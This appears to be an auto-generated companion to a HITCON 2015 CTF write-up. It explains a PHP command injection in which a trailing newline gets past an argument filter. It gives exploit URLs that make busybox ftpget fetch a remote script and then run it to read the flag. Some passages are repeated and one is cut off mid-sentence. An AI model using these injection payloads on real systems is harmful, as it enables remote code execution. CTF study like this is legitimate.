# babyfirst (web 100)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FE30B40135A0D79F`
> Repository: pwning/public-writeup
> Original path: hitcon2015/web100-babyfirst/writeup.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2015/web100-babyfirst/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Hitcon 2015
**Difficulty:** 

## Description

When you browse to the website, you see the PHP code that is running on index page. The program creates a sandbox directory using the $_SERVER['REMOTE_ADDR'] (aka your IP address) if it doesn't exist already, and changes the directory into it. Then, it parses the GET parameter called args. The program iterates through $args array and verifies that they only contain letters, numbers and underscores. However, it is possible to match with a string that ends with a new line (%0A). This allows us to inject custom shell commands when it does exec with our $args.

## Concept

When you browse to the website, you see the PHP code that is running on index page. The program creates a sandbox directory using the $_SERVER['REMOTE_ADDR'] (aka your IP address) if it doesn't exist already, and changes the directory into it. Then, it parses the GET parameter called args. The program iterates through $args array and verifies that they only contain letters, numbers and underscores. However, it is possible to match with a string that ends with a new line (%0A). This allows us to inject custom shell commands when it does exec with our $args.

## Objective

Reproduce the documented solution for babyfirst (web 100) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The bugs
- Exploit
- Exploit (command 2)

## Tools

file

## Phases

### analysis: The bugs

When you browse to the website, you see the PHP code that is running on index page. The program creates a sandbox directory using the $_SERVER['REMOTE_ADDR'] (aka your IP address) if it doesn't exist already, and changes the directory into it. Then, it parses the GET parameter called args. The program iterates through $args array and verifies that they only contain letters, numbers and underscores. However, it is possible to match with a string that ends with a new line (%0A). This allows us to

### exploitation: Exploit

First, we run a shell command to download a shell script that we can execute later. Then, we run the downloaded script. The shell script redirects output to a file which we can download by going to /sandbox/. To get the flag, the script runs /read_flag.

Documented artifact:
http://{target_ip}/?args[]=aa%0a&args[]=busybox&args[]=ftpget&args[]=&args[]=script

**Expected:** output to a file which we can download by going to /sandbox/.

### exploitation: Exploit (command 2)

First, we run a shell command to download a shell script that we can execute later. Then, we run the downloaded script. The shell script redirects output to a file which we can download by going to /sandbox/. To get the flag, the script runs /read_flag.

Documented artifact:
http://{target_ip}/?args[]=aa%0a&args[]=sh&args[]=script

**Expected:** output to a file which we can download by going to /sandbox/.

## Source

- Repository: `pwning/public-writeup`
- Path: `hitcon2015/web100-babyfirst/writeup.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2015/web100-babyfirst/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
